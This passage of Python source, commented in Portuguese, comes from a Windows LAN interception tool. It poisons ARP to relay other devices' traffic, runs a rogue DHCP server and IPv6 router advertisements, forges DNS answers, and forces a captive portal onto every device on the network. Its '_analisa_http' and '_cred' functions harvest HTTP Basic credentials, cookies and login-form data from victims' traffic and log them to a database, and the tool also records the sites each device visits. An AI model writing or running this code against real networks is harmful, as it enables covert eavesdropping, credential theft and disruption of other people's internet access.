        if self.modo_fwd == "sistema" and not self.hotspot:
            self._liga_sistema()
        self._parar_sniffer()
        if self.dhcp_rogue:
            # DHCP falso so roda dentro de _inspect(), que so recebe pacote
            # via sniffer - parar o sniffer acima ja deixava isso inerte
            # mesmo com a flag/checkbox continuando "ligado", e ele
            # voltaria sozinho (sem o usuario pedir de novo) assim que
            # qualquer outro aparelho fosse espiado e o sniffer reiniciasse.
            self.dhcp_rogue = False
            self.add_log("DHCP falso desligado (Restaurar tudo desliga tudo).")
        if self.ra_ativo:
            # RA (SLAAC) IPv6 falso tambem afeta a rede inteira, nao so um
            # aparelho - igual o DHCP falso, "Restaurar tudo" tem que
            # desligar de verdade, nao so devolver os aparelhos individuais.
            self.ra_ligar(False)
        if self.portal_on:
            # Portal mantem servidor HTTP e regra de firewall de pé; sem
            # isto "Restaurar tudo" deixava os dois rodando.
            self.portal_desligar()
        self.add_log("Rede restaurada.")

    def panico(self):
        self.restore_all()
        self.modo_forte = False
        self.add_log("PANICO.")

    # ---- blacklist
    def black_add(self, texto):
        dominio = dominio_limpo(texto)
        if not dominio or "." not in dominio:
            return None
        self.blacklist.add(dominio)
        self._garantir_sniffer()
        ativos = [d.ip for d in self.devices.values() if d.state != "ok"]
        self.add_log(f"dominio bloqueado: {dominio}")
        if not ativos:
            self.add_log("aviso: sem aparelho espiado o DNS dele nao passa por voce")
        return dominio

    def black_del(self, dominio):
        self.blacklist.discard(dominio)
        self.add_log(f"dominio liberado: {dominio}")

    # ---- apps
    def bloquear_app(self, nome):
        if nome not in APPS:
            return
        dominios, prts = APPS[nome]
        self.apps_ativos[nome] = True
        for d in dominios:
            self.blacklist.add(d)
        antes = len(self.portas_app)
        self.portas_app.update(prts)
        self._garantir_sniffer()
        if len(self.portas_app) > antes:
            with self.lock:
                alvos = [d.ip for d in self.devices.values() if d.state != "ok"]
            for ip in alvos:
                self.fw_app(ip, True)
        self.add_log(f"APP BLOQUEADO: {nome} "
                     f"({len(dominios)} dominios"
                     + (f", portas {sorted(prts)}" if prts else "") + ")")

    def liberar_app(self, nome):
        if nome not in APPS:
            return
        dominios, prts = APPS[nome]
        self.apps_ativos.pop(nome, None)
        for d in dominios:
            outros = [n for n in self.apps_ativos if n in APPS
                      and d in APPS[n][0]]
            if not outros:
                self.blacklist.discard(d)
        usadas = set()
        for n in self.apps_ativos:
            usadas.update(APPS[n][1])
        removidas = self.portas_app - usadas
        self.portas_app = usadas
        with self.lock:
            alvos = [d.ip for d in self.devices.values() if d.state != "ok"]
        if removidas:
            guarda = self.portas_app
            self.portas_app = removidas
            for ip in alvos:
                self.fw_app(ip, False)
            self.portas_app = guarda
        self.add_log(f"APP LIBERADO: {nome}")

    # ---- captura
    def iniciar(self):
        self.diag_abrir()
        self.add_log(f"VERSAO {VERSAO} carregada")
        if self.hotspot:
            self.add_log("MODO HOTSPOT: este PC e o roteador da rede.")
        self.preparar_forwarding()
        self.add_log("modo transparencia: nomes por SNI/DNS/PTR, quic preservado")
        threading.Thread(target=self._poison_loop, daemon=True).start()
        threading.Thread(target=self._worker, daemon=True).start()
        threading.Thread(target=self._sender, daemon=True).start()
        threading.Thread(target=self._vigia_loop, daemon=True).start()
        threading.Thread(target=self._checar_bandas, daemon=True).start()
        threading.Thread(target=self._estado_loop, daemon=True).start()

    def _estado_snapshot(self):
        """Retrato minimo do que precisa ser desfeito na rede se este
        processo sumir sem avisar. Lido pelo vc_watchdog.py."""
        with self.lock:
            pares = [[d.ip, self._mac_alvo(d), d.state]
                     for d in self.devices.values() if d.state != "ok"]
            bloqueados = list(self.bloqueados_fw)
        return {"iface": self.iface, "my_mac": self.my_mac,
                "gw_ip": self.gw_ip, "gw_mac": self.gw_mac,
                "modo_fwd": self.modo_fwd, "ra_ativo": self.ra_ativo,
                "pares": pares, "bloqueados_fw": bloqueados}

    def _estado_loop(self):
        while not self.stop:
            try:
                tmp = ESTADO_WATCHDOG + ".tmp"
                with open(tmp, "w", encoding="utf-8") as f:
                    json.dump(self._estado_snapshot(), f)
                os.replace(tmp, ESTADO_WATCHDOG)  # atomico - watchdog nunca le arquivo pela metade
            except Exception:
                pass
            time.sleep(2)

    def _sniff_loop(self):
        # Captura TUDO endereçado ao nosso MAC (real ou falso), não só
        # HTTP/HTTPS/DNS: QUIC (udp 443), DoT, NTP, mDNS, jogos etc tambem
        # precisam passar por _callback->_relay, senao o aparelho espiado
        # perde parte da internet (era o motivo do Android "travar a
        # internet toda" ao clicar em Espiar: o filtro antigo so deixava
        # passar 3 portas, o resto sumia sem ser reencaminhado. Tambem
        # ficava preso ao(s) MAC(s) presentes no momento em que a thread
        # do sniffer nascia, entao um 2o aparelho espiado depois nunca
        # era capturado).
        filtro = f"ip and (ether dst {self.my_mac} or ether dst {FAKE_MAC})"
        self.diag(f"sniffer: iniciando com filtro {filtro}", "sniff")
        while self.sniff_on and not self.stop:
            try:
                sniff(iface=self.iface, filter=filtro, prn=self._callback,
                      store=False, stop_filter=lambda _: not self.sniff_on)
                self.diag("sniffer: laco encerrado normalmente", "sniff")
            except Exception as e:
                self.sniff_ok = False
                self.add_log(f"captura caiu: {e}")
                self.diag(f"sniffer: ERRO {e}", "erro")
                time.sleep(1.5)

    def _callback(self, p):
        try:
            self.sniff_ok = True
            self.pkts += 1
            if IP in p:
                self.bytes += len(p)
                if self.pcap_writer:
                    try:
                        self.pcap_writer.write(p)
                    except Exception:
                        pass
                self._relay(p)
            if IP in p and (DNS in p or TCP in p or UDP in p or DHCP in p):
                self._enqueue(p)
        except Exception as e:
            self.perdidos += 1
            self._erro("callback", f"erro no callback: {e}")

    def _enqueue(self, p):
        try:
            self.fila.put_nowait(p)
        except queue.Full:
            self.perdidos += 1

    def _relay(self, p):
        if Ether not in p or IP not in p:
            return
        e = p[Ether]
        ip = p[IP]
        dst = (e.dst or "").lower()

        interceptado = dst in (self.my_mac, FAKE_MAC)
        if not interceptado and dst != self.gw_mac:
            return

        with self.lock:
            d_origem = self.devices.get(ip.src)
            d_destino = self.devices.get(ip.dst)

        if d_origem is not None:
            d, para_gw = d_origem, True
        elif d_destino is not None:
            d, para_gw = d_destino, False
        else:
            self._diag_pkt(("semdev", dst),
                           f"frame sem aparelho conhecido dst={dst} "
                           f"{ip.src}->{ip.dst}")
            return

        bloqueado = d.state in ("blocked", "cut", "kicked")

        if interceptado:
            self.arp_ok += 1
            self._arp_ok_ip[d.ip] = self._arp_ok_ip.get(d.ip, 0) + 1
        elif bloqueado:
            self.arp_falhou += 1
            self._arp_falhou_ip[d.ip] = self._arp_falhou_ip.get(d.ip, 0) + 1
            self._diag_pkt(("direto", d.ip),
                           f"FUGA: {d.ip} falou direto com o roteador "
                           f"({ip.src}->{ip.dst})")
            self._reforcar(d.ip, self._mac_alvo(d))
            return

        if bloqueado:
            self.sinkhole += 1
            self._diag_pkt(("drop", d.ip),
                           f"DROP {d.ip} estado={d.state} {ip.src}->{ip.dst}")
            return
        if self.modo_forte and self._forte(ip):
            self._diag_pkt(("forte", d.ip), f"DROP quic {d.ip} -> {ip.dst}")
            return
        if self._porta_app(ip):
            self._diag_pkt(("app", d.ip), f"DROP app {d.ip} porta")
            return
        if self._portal_restringe(ip, d):
            self._diag_pkt(("portal", d.ip),
                           f"DROP portal (so porta 80/53 liberada) {d.ip} -> {ip.dst}")
            return
        if d.state == "limited" and d.limit_kbps > 0 and self._sem_banda(d, p):
            self._diag_pkt(("limite", d.ip), f"DROP (limite de velocidade) {d.ip}")
            return

        if self.modo_fwd == "sistema":
            # Com o roteamento nativo do Windows ligado (IPEnableRouter=1 +
            # RemoteAccess rodando - preparar_forwarding() so faz isso
            # quando "sistema" funciona), o KERNEL ja encaminha esse
            # pacote SOZINHO assim que ele chega na nossa placa, e e
            # exatamente pra isso que o roteamento nativo foi ligado. Sem
            # este corte, o codigo abaixo reenviava o MESMO pacote de
            # novo por cima via sendp() proprio - toda captura ficava
            # DUPLICADA (uma copia entregue pelo kernel, outra pela fila
            # self.envio/_sender()). Era exatamente o que os logs
            # mostravam so de abrir o programa com "sistema" ativo: fila
            # (self.envio, limite 60000) enchendo ate o teto em segundos e
            # "perdidos" disparando pros milhares - o dobro de trafego
            # saturando o Wi-Fi (meio compartilhado) e travando a rede
            # inteira, nao so quem estava sendo espiado. So reenvia aqui
            # quando "python" e o relay de verdade (roteamento nativo
            # indisponivel/desligado) - nesse caso ninguem mais encaminha
            # o pacote alem de nos.
            #
            # Efeito colateral HONESTO: "modo forte" (bloquear QUIC/DoT),
            # o bloqueio por app (_porta_app) e a restricao do Portal
            # (_portal_restringe) so funcionam derrubando o pacote AQUI -
            # em modo "sistema" o kernel ja forwarda esses mesmos pacotes
            # pelo caminho dele, entao esses tres continuam sem efeito
            # real nesse modo (so ganham efeito se alguem adicionar regra
            # de firewall/netsh equivalente, que e o que "Bloquear"/
            # "Expulsar" ja fazem e por isso continuam funcionando aqui
            # mesmo sem o sendp manual). O limitador de banda (Shaper) usa
            # QoS do Windows por fora disto e tambem nao depende deste
            # reenvio.
            return

        alvo = self.gw_mac if para_gw else self._mac_alvo(d)
        if not alvo:
            self._diag_pkt(("semmac", d.ip),
                           f"sem MAC real para {d.ip}, frame descartado")
            return
        e.src = self.my_mac
        e.dst = alvo
        del p[IP].chksum
        del p[IP].len
        try:
            self.envio.put_nowait(p)
            self.fwd_pkts += 1
        except queue.Full:
            self.perdidos += 1
            self._erro("envio_cheio", "fila de envio cheia")

    def _sem_banda(self, d, p):
        # Balde de token por aparelho: credito cresce a kbit/s (convertido
        # pra bytes/s), com estouro maximo de 0.5s de credito acumulado
        # (evita rajada grande, mas nao fica travando a cada pacote). So
        # chamado para quem esta "limited" - quem nao tem limite nem passa
        # por aqui. Retorna True quando o pacote deve ser descartado
        # (sem credito suficiente agora).
        agora = time.time()
        tam = len(bytes(p))
        taxa = d.limit_kbps * 1000 / 8
        decorrido = max(0.0, agora - d._bal_ts)
        d._bal = min(taxa * 0.5, d._bal + decorrido * taxa)
        d._bal_ts = agora
        if d._bal < tam:
            return True
        d._bal -= tam
        return False

    def _porta_app(self, ip):
        if not self.portas_app:
            return False
        if TCP in ip and ip[TCP].dport in self.portas_app:
            return True
        if UDP in ip and ip[UDP].dport in self.portas_app:
            return True
        return False

    @staticmethod
    def _forte(ip):
        if UDP in ip and ip[UDP].dport in (443, 853, 784):
            return True
        if TCP in ip and ip[TCP].dport == 853:
            return True
        return False

    def _portal_restringe(self, ip, d):
        # Sem isto, o DNS forjado em _portal_dns nao adiantava nada: o
        # aparelho so precisa do DNS forjado na PRIMEIRA vez que pede aquele
        # nome (depois ele guarda a resposta real em cache, ou alcanca o
        # destino por IP fixo/hardcoded, ou a app so reusa uma conexao TCP
        # TLS que ja estava aberta de antes de ligar o portal) e o relay
        # deixava passar normalmente pra qualquer porta - o aparelho
        # simplesmente continuava conversando direto com o site de
        # verdade. Com o portal ligado, so libera DNS (53) e HTTP puro
        # (80, onde nosso servidor do portal escuta) pra quem esta "em
        # tratamento"; qualquer outra porta (HTTPS 443 incluso) e
        # descartada, forcando qualquer tentativa de navegacao em texto
        # puro a cair no nosso servidor. HTTPS direto vai falhar/travar de
        # proposito - e esperado (nao ha certificado valido pra forjar
        # TLS de um dominio arbitrario), e e a mesma limitacao de qualquer
        # portal cativo de roteador domestico.
        if not self.portal_on or d.state == "ok":
            return False
        if UDP in ip and ip[UDP].dport == 53:
            return False
        if TCP in ip and ip[TCP].dport == 80:
            return False
        return True

    def _worker(self):
        while not self.stop:
            try:
                p = self.fila.get(timeout=0.5)
            except queue.Empty:
                continue
            try:
                self._inspect(p)
            except Exception as e:
                self._erro("inspect", f"erro na inspecao: {e}")

    def _inspect(self, p):
        if IP not in p:
            return
        src, dst = p[IP].src, p[IP].dst
        with self.lock:
            d = self.devices.get(src)
            if d:
                d.last_seen = time.time()
                d.up += len(p)
            d2 = self.devices.get(dst)
            if d2:
                d2.down += len(p)
        if d is None and d2 is None:
            return
        if DHCP in p:
            self._dhcp(p)
            if self.dhcp_rogue:
                self._dhcp_falso(p)
            return
        if DNS in p and p[DNS].qd:
            if p[DNS].qr == 0:
                nome = p[DNS].qd.qname.decode("utf-8", "ignore").rstrip(".").lower()
                if nome and not nome.endswith(".arpa"):
                    if not self._portal_dns(p, src, nome):
                        self._sinkhole(p, src, nome)
                    self._site(src, nome, "")
            else:
                self._nomes_dns(p)
            return
        if d is not None and TCP in p and Raw in p and p[TCP].dport == 443:
            self._sni_alimenta(p, src)
        if d is not None:
            self._conexao(d, p)
        if TCP in p and Raw in p and d is not None:
            self._analisa_http(p, src)

    def _nomes_dns(self, p):
        try:
            nome = p[DNS].qd.qname.decode("utf-8", "ignore").rstrip(".").lower()
        except Exception:
            return
        agora = time.time()
        try:
            for i in range(int(p[DNS].ancount or 0)):
                rr = p[DNS].an[i]
                if getattr(rr, "type", 0) in (1, 28) and rr.rdata:
                    ip = str(rr.rdata)
                    self.nomes_ip[ip] = (nome, agora)
        except Exception:
            pass
        if len(self.nomes_ip) > 4000:
            corte = agora - 900
            self.nomes_ip = {k: v for k, v in self.nomes_ip.items() if v[1] > corte}

    def _conexao(self, d, p):
        if IP not in p:
            return
        dst = p[IP].dst
        if dst.startswith(("127.", "224.", "239.", "255.")):
            return
        if dst != self.gw_ip:
            # "dst comeca com 172." tratava QUALQUER 172.x.x.x como rede
            # local (so 172.16.0.0/12 e privado) - um IP publico como
            # 172.217.x.x (Google/YouTube, muito usado por Android) nunca
            # aparecia na lista de Conexoes por engano. ipaddress.is_private
            # cobre 10/8, 172.16/12 e 192.168/16 direito.
            try:
                if ipaddress.ip_address(dst).is_private:
                    return
            except ValueError:
                pass
        porta = 0
        proto = "?"
        if TCP in p:
            porta = p[TCP].dport
            proto = "TCP"
        elif UDP in p:
            porta = p[UDP].dport
            proto = "UDP"
        if not porta:
            return
        chave = (d.ip, dst, porta)
        agora = time.time()
        if agora - self._cool.get(chave, 0) < 10:
            return
        self._cool[chave] = agora
        nome = self._nome_do_pacote(p, dst)
        with self.lock:
            d.conexoes.append((agora, dst, nome, porta, proto))
            del d.conexoes[:-200]
        self.diag(f"conexao {d.ip} -> {nome or dst} {proto}/{porta}", "conexao")
        if nome and porta in (80, 443):
            self._site(d.ip, nome, "", forcar=True)

    def _sni_alimenta(self, p, src):
        try:
            dst = p[IP].dst
        except Exception:
            dst = ""
        chave = (src, p[TCP].sport)
        self.flows[chave] = (self.flows.get(chave, b"") + bytes(p[Raw].load))[-6144:]
        if len(self.flows) > 3000:
            self.flows = dict(list(self.flows.items())[-2000:])
        if chave in self.sni_ok:
            return
        host = self._sni(self.flows[chave])
        if not host:
            return
        self.sni_ok.add(chave)
        with self.lock:
            self.sni_nomes[dst] = (host, time.time())
            d = self.devices.get(src)
            if d:
                for i in range(len(d.conexoes) - 1, max(-1, len(d.conexoes) - 5), -1):
                    item = d.conexoes[i]
                    if item[1] == dst and not item[2]:
                        d.conexoes[i] = (item[0], item[1], host, item[3], item[4])
        self.diag(f"SNI {src} => {host}", "tls")
        self._site(src, host, "", forcar=True)
        threading.Thread(target=self._cert, args=(src, p), daemon=True).start()

    def _dhcp(self, p):
        try:
            mac = norm(p[Ether].src)
            for o in p[DHCP].options:
                if not isinstance(o, tuple):
                    continue
                if o[0] == "hostname":
                    nome = o[1].decode("utf-8", "ignore")[:40]
                    self.diag(f"dhcp hostname {p[Ether].src} => {nome}", "dhcp")
                    with self.lock:
                        for d in self.devices.values():
                            if d.mac == mac and nome:
                                d.dhcp_name = nome
                elif o[0] == "vendor_class_id":
                    # opcao 60 do DHCP - muito aparelho manda algo
                    # reconhecivel aqui (ex: "android-dhcp-14", "MSFT 5.0",
                    # "dhcpcd-x.x.x") mesmo quando nao responde UPnP/SNMP/
                    # mDNS; so usa como modelo quando ainda nao tem nenhum.
                    vc = o[1]
                    if isinstance(vc, bytes):
                        vc = vc.decode("utf-8", "ignore")
                    vc = (vc or "").strip()[:40]
                    if vc:
                        self.diag(f"dhcp vendor_class {p[Ether].src} => {vc}", "dhcp")
                        with self.lock:
                            for d in self.devices.values():
                                if d.mac == mac and not d.modelo:
                                    d.modelo = vc
        except Exception:
            pass

    def _ip_livre(self):
        while True:
            self._ip_seq += 1
            if self._ip_seq > 250:
                self._ip_seq = 100
            ip = self.my_ip.rsplit(".", 1)[0] + "." + str(self._ip_seq)
            with self.lock:
                ocupado = ip in self.devices or ip in (self.my_ip, self.gw_ip)
            if not ocupado:
                return ip

    def _dhcp_falso(self, p):
        try:
            tipo = None
            for o in p[DHCP].options:
                if isinstance(o, tuple) and o[0] == "message-type":
                    tipo = o[1]
            if tipo not in (1, 3):
                return
            ip_oferecido = self._ip_livre() if tipo == 1 else (p[BOOTP].yiaddr or self._ip_livre())
            resp = (Ether(dst="ff:ff:ff:ff:ff:ff", src=self.my_mac) /
                    IP(src=self.my_ip, dst="255.255.255.255") /
                    UDP(sport=67, dport=68) /
                    BOOTP(op=2, yiaddr=ip_oferecido, siaddr=self.my_ip,
                          chaddr=p[BOOTP].chaddr, xid=p[BOOTP].xid) /
                    DHCP(options=[("message-type", "offer" if tipo == 1 else "ack"),
                                  ("server_id", self.my_ip),
                                  ("router", self.my_ip),
                                  ("name_server", self.my_ip),
                                  ("subnet_mask", "255.255.255.0"),
                                  ("lease_time", 3600), "end"]))
            self._sendp(resp)
            self.diag(f"dhcp falso tipo={tipo} ip={ip_oferecido} para {p[Ether].src}", "dhcp")
            if tipo == 3:
                self.add_log(f"DHCP falso: {p[Ether].src} recebeu {ip_oferecido}")
        except Exception as e:
            self._erro("dhcp_falso", f"erro dhcp falso: {e}")

    def _sinkhole(self, p, src, nome):
        if not self.blacklist:
            return
        if not any(nome == b or nome.endswith("." + b) for b in self.blacklist):
            return
        with self.lock:
            d = self.devices.get(src)
        if not d or d.state == "ok":
            return
        alvo = self._mac_alvo(d) or BRD
        try:
            tipo = p[DNS].qd.qtype
        except Exception:
            tipo = 1
        if tipo == 28:
            resp = (Ether(dst=alvo, src=self.my_mac) / IP(src=p[IP].dst, dst=src) /
                    UDP(sport=53, dport=p[UDP].sport) /
                    DNS(id=p[DNS].id, qr=1, aa=1, qd=p[DNS].qd))
        else:
            resp = (Ether(dst=alvo, src=self.my_mac) / IP(src=p[IP].dst, dst=src) /
                    UDP(sport=53, dport=p[UDP].sport) /
                    DNS(id=p[DNS].id, qr=1, aa=1, qd=p[DNS].qd,
                        an=DNSRR(rrname=p[DNS].qd.qname, type="A", ttl=60,
                                 rdata="0.0.0.0")))
        self._sendp(resp)
        chave = ("blk", src, nome)
        if time.time() - self._cool.get(chave, 0) > 30:
            self._cool[chave] = time.time()
            self.add_log(f"dominio {nome} bloqueado para {src}")

    # ---- credenciais
    def _cred(self, ip, tipo, dado):
        dado = (dado or "").strip()
        if not dado:
            return
        chave = (ip, dado[:120])
        if time.time() - self._cool.get(chave, 0) < 20:
            return
        self._cool[chave] = time.time()
        with self.lock:
            d = self.devices.get(ip)
            mac = d.mac if d else ""
            if d:
                d.creds.append((time.time(), tipo, dado[:600]))
                del d.creds[:-80]
        self.cred_log.append((time.time(), ip, mac, tipo, dado[:600]))
        del self.cred_log[:-500]
        db_cred(ip, mac, tipo, dado[:600])
        self.add_log(f"CRED {ip} [{tipo}] {dado[:90]}")
        self.diag(f"credencial {ip} [{tipo}] {dado[:200]}", "cred")

    def _analisa_http(self, p, src):
        try:
            dados = bytes(p[Raw].load)
        except Exception:
            return
        if p[TCP].dport == 443 or p[TCP].sport == 443:
            return
        if p[TCP].dport == 80:
            texto = dados.decode("latin-1", "ignore")
            mu = re.search(r"^User-Agent:\s*([^\r\n]+)", texto, re.M)
            if mu:
                with self.lock:
                    d = self.devices.get(src)
                    if d and not d.ua:
                        d.ua = mu.group(1)[:180]
                        d.modelo = modelo_por_ua(d.ua)
                        self.diag(f"user-agent {src}: {d.ua}", "http")
            mh = re.search(r"^Host:\s*([^\r\n]+)", texto, re.M)
            if mh:
                url = ""
                m = re.search(r"^GET\s+(\S+)\s+HTTP", texto, re.M)
                if m:
                    url = m.group(1)[:180]
                host = mh.group(1).strip().lower()
                self.diag(f"http {src} host={host} url={url}", "http")
                self._site(src, host, url)
            host = mh.group(1).strip() if mh else ""
            a = re.search(r"^Authorization:\s*Basic\s+([A-Za-z0-9+/=]+)", texto, re.M)
            if a:
                try:
                    dec = base64.b64decode(a.group(1)).decode("latin-1", "ignore")
                except Exception:
                    dec = a.group(1)
                self._cred(src, "basic " + host, dec)
            ck = re.search(r"^Cookie:\s*([^\r\n]+)", texto, re.M)
            if ck:
                self._cred(src, "cookie " + host, ck.group(1)[:300])
            corpo = re.search(r"^[A-Z]+ \S+ HTTP/1\.[01]\r?\n(?:.*\r?\n)*?\r?\n(.+)$",
                              texto, re.S)
            if corpo:
                b = corpo.group(1).strip()
                if b and len(b) < 3000 and RE_CRED.search(b):
                    self._cred(src, "form " + host, b)

    @staticmethod
    def _sni(dados):
        try:
            i = dados.find(b"\x16\x03")
            if i < 0:
                return None
            b = dados[i:]
            if len(b) < 6:
                return None
            ln = int.from_bytes(b[3:5], "big")
            if len(b) < 5 + ln:
                return None
            hs = b[5:5 + ln]
            if not hs or hs[0] != 1:
                return None
            p = 4 + 2 + 32
            p += 1 + hs[p]
            c = int.from_bytes(hs[p:p + 2], "big")
            p += 2 + c
            p += 1 + hs[p]
            if p + 2 > len(hs):
                return None
            el = int.from_bytes(hs[p:p + 2], "big")
            p += 2
            fim = min(len(hs), p + el)
            while p + 4 <= fim:
                et = int.from_bytes(hs[p:p + 2], "big")
                l = int.from_bytes(hs[p + 2:p + 4], "big")
                p += 4
                if et == 0:
                    q = p + 2
                    nl = int.from_bytes(hs[q + 1:q + 3], "big")
                    return hs[q + 3:q + 3 + nl].decode("ascii", "ignore").lower()
                p += l
        except Exception:
            return None
        return None

    def _cert(self, src, p):
        try:
            if p[TCP].dport != 443:
                return
            with self.lock:
                d = self.devices.get(src)
            if d and d.cert:
                return
            import ssl
            s = socket.socket()
            s.settimeout(2.0)
            s.connect((p[IP].dst, 443))
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            with ctx.wrap_socket(s, server_hostname=p[IP].dst) as ss:
                cert = ss.getpeercert(binary_form=True)
            if cert and d:
                d.cert = f"{len(cert)} bytes"
                self.diag(f"certificado de {p[IP].dst} medido: {len(cert)} bytes", "tls")
        except Exception:
            pass

    def _site(self, ip, host, url, forcar=False):
        if ip in (self.my_ip, self.gw_ip):
            return
        host = host.lower().strip()
        if not host:
            return
        chave = (ip, host)
        agora = time.time()
        if agora - self._cool.get(chave, 0) < 15:
            return
        self._cool[chave] = agora
        ruido = False if forcar else eh_ruido(host)
        with self.lock:
            d = self.devices.get(ip)
            if d:
                d.sites.append((agora, host, url, ruido))
                del d.sites[:-80]
            mac = d.mac if d else ""
        self.site_log.append((agora, ip, host, url, ruido))
        del self.site_log[:-500]
        db_site(ip, mac, host, url, ruido)
        self.diag(f"site {ip} {host} {url} ruido={ruido}", "site")

    # ---- portal cativo
    def _intent(self, url):
        u = urllib.parse.urlsplit(url if "://" in url else "https://" + url)
        resto = (u.netloc or "www.google.com") + (u.path or "/")
        if u.query:
            resto += "?" + u.query
        return (f"intent://{resto}#Intent;scheme={u.scheme or 'https'};"
                f"package=com.android.chrome;end")

    def _portal_pagina(self):
        try:
            with open(PORTAL_HTML, "r", encoding="utf-8") as f:
                modelo = f.read()
        except Exception:
            modelo = ("<html><meta name=viewport content='width=device-width'>"
                      "<body style='font:20px sans-serif;padding:30px'>"
                      "<h1>Clique para continuar</h1><a href='{{INTENT}}'>"
                      "abrir</a></body></html>")

        # Ensure all replacements return strings
        portal_url = self.portal_url or ""
        host_value = dominio_limpo(portal_url) or ""
        intent_value = self._intent(portal_url) or ""

        return (modelo.replace("{{URL}}", portal_url)
                     .replace("{{HOST}}", host_value)
                     .replace("{{INTENT}}", intent_value))

    def _portal_fw(self, ligar):
        if not IS_WIN:
            return True
        if ligar:
            r = run(["netsh", "advfirewall", "firewall", "add", "rule",
                     "name=VC_portal", "dir=in", "action=allow", "protocol=TCP",
                     "localport=80"])
        else:
            r = run(["netsh", "advfirewall", "firewall", "delete", "rule",
                     "name=VC_portal"])
        return bool(r and r.returncode == 0)

    def portal_ligar(self, url):
        url = (url or "").strip()
        if not url:
            return False, "informe a URL"
        if "://" not in url:
            url = "https://" + url
        if not urllib.parse.urlsplit(url).netloc:
            return False, "URL invalida"
        self.portal_url = url
        if self.portal_on:
            return True, "portal ja estava ligado"
        if not self._portal_fw(True):
            self.diag("portal: regra de firewall falhou", "portal")
        pagina = self._portal_pagina().encode("utf-8")
        motor = self

        class Handler(BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def log_message(self, *a):
                pass

            def _responde(self, codigo, corpo=b"", extra=None):
                self.send_response(codigo)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.send_header("Content-Length", str(len(corpo)))
                self.send_header("Cache-Control", "no-store, no-cache, must-revalidate")
                self.send_header("Connection", "close")
                for k, v in (extra or {}).items():
                    self.send_header(k, v)
                self.end_headers()
                if corpo:
                    self.wfile.write(corpo)

            def do_GET(self):
                caminho = urllib.parse.urlsplit(self.path).path
                motor.diag(f"portal: GET {caminho} de {self.client_address[0]}", "portal")
                if caminho in ("/", "/index.html", "/portal"):
                    self._responde(200, pagina)
                    # Aparelho bateu na pagina de verdade (nao foi so a
                    # sonda automatica do SO testando conexao) - a partir
                    # daqui ele volta a navegar normal, igual portal
                    # cativo de roteador de verdade libera depois que voce
                    # ve a pagina. Sem isto, quem _portal_capturar() pegou
                    # sozinho ficava preso pra sempre (sem internet
                    # nenhuma) enquanto o Portal estivesse ligado.
                    motor._portal_liberar(self.client_address[0])
                elif caminho == "/ir":
                    self._responde(302, b"", {"Location": motor.portal_url})
                    motor._portal_liberar(self.client_address[0])
                elif caminho in ("/connecttest.txt", "/ncsi.txt"):
                    # Windows NCSI espera literalmente esse texto com 200 pra
                    # achar que tem internet - qualquer outra coisa (inclusive
                    # isto aqui, de proposito) ele considera rede com portal.
                    self._responde(200, b"Microsoft Connect Test")
                elif caminho in ("/generate_204", "/gen_204"):
                    # Android/ChromeOS: so aceitam 204 vazio como "tenho
                    # internet"; qualquer outro status (302 aqui) faz o
                    # aparelho abrir a tela de login - SE o aparelho tiver
                    # uma tela de login pra abrir. Varias Smart TV so usam
                    # isto pra um check interno (tem/nao tem internet) sem
                    # nenhuma UI de portal pro usuario - nesse caso nao tem
                    # nada que o servidor possa responder que force uma tela
                    # a aparecer, a limitacao e do firmware da TV.
                    self._responde(302, b"",
                                   {"Location": "http://" + motor.my_ip + "/"})
                elif caminho == "/favicon.ico":
                    self._responde(200, b"")
                else:
                    self._responde(302, b"",
                                   {"Location": "http://" + motor.my_ip + "/"})

            def do_HEAD(self):
                self.do_GET()

        try:
            # TEM que ser a porta 80: toda sonda de portal cativo (Android,
            # iOS/macOS, Windows NCSI) e o proprio redirecionamento de "/"
            # em do_GET() batem direto em http://<ip>/ sem porta, ou seja,
            # porta 80 implicita. O servidor estava subindo na 8080 (e so a
            # regra do firewall e a mensagem de erro abaixo já esperavam a
            # 80) - a sonda nunca achava nada ouvindo, conexao recusada, e
            # o portal parecia "nao funcionar" mesmo depois do DNS forjado
            # certo.
            self.portal_http = ThreadingHTTPServer(("0.0.0.0", 80), Handler)
        except Exception as e:
            self.portal_http = None
            return False, f"porta 80 indisponivel: {e}"
        self.portal_on = True
        self.portal_th = threading.Thread(target=self.portal_http.serve_forever,
                                          daemon=True)
        self.portal_th.start()
        self._garantir_sniffer()
        self.diag(f"portal ligado: {self.portal_url}", "portal")
        with self.lock:
            self._portal_liberados.clear()
        # Captura automatica: pega todo mundo que ja esta "ok" agora, e
        # dispara a varredura periodica pra pegar quem ENTRAR na rede
        # depois - exatamente como um wifi publico de verdade, ninguem
        # precisa clicar em "Espiar" pra cair na pagina.
        self._portal_capturar_todos()
        threading.Thread(target=self._portal_scan_loop, daemon=True).start()
        return True, "portal ligado"

    def _portal_liberar(self, ip):
        # So libera quem o PROPRIO portal capturou sozinho - quem o
        # usuario bloqueou/espiou na mao por outro motivo continua preso
        # do jeito que estava, carregar a pagina do portal nao desfaz
        # isso.
        with self.lock:
            tinha = ip in self._portal_capturados
            self._portal_capturados.discard(ip)
            self._portal_liberados.add(ip)
        if tinha:
            self.despioar(ip)
            self.diag(f"portal: {ip} bateu na pagina, liberado de volta "
                      f"pra internet normal", "portal")

    def _portal_capturar(self, ip):
        # Poe o aparelho em "espiando" sozinho, so pra valer o Portal (DNS
        # forjado + so porta 80/53 liberada, ver _portal_dns/
        # _portal_restringe) - ninguem precisou selecionar ele na lista
        # nem clicar em Espiar. Marca em _portal_capturados pra devolver
        # pra "ok" depois, quando o Portal desligar.
        with self.lock:
            d = self.devices.get(ip)
            pode = (bool(d) and ip not in (self.my_ip, self.gw_ip)
                    and d.state == "ok" and ip not in self._portal_liberados)
        if not pode:
            return
        self.spy(ip)
        self._portal_capturados.add(ip)
        self.diag(f"portal: capturou {ip} sozinho (aparelho novo/ja na rede)", "portal")

    def _portal_capturar_todos(self):
        with self.lock:
            ips = [d.ip for d in self.devices.values() if d.state == "ok"]
        for ip in ips:
            self._portal_capturar(ip)

    def _portal_scan_loop(self):
        # So roda enquanto o portal estiver ligado. varredura (scan())
        # ja descobre aparelho novo sozinha; o que faltava era repetir
        # ela sem o usuario precisar clicar em "Escanear" toda hora (so
        # rodava 1x, no abrir do programa) e capturar quem aparecesse.
        # E isso que faz "conectou no wifi -> caiu na pagina" acontecer
        # de verdade, sem nenhum clique.
        while self.portal_on and not self.stop:
            try:
                self.scan(f"{self.my_ip}/24")
                self._portal_capturar_todos()
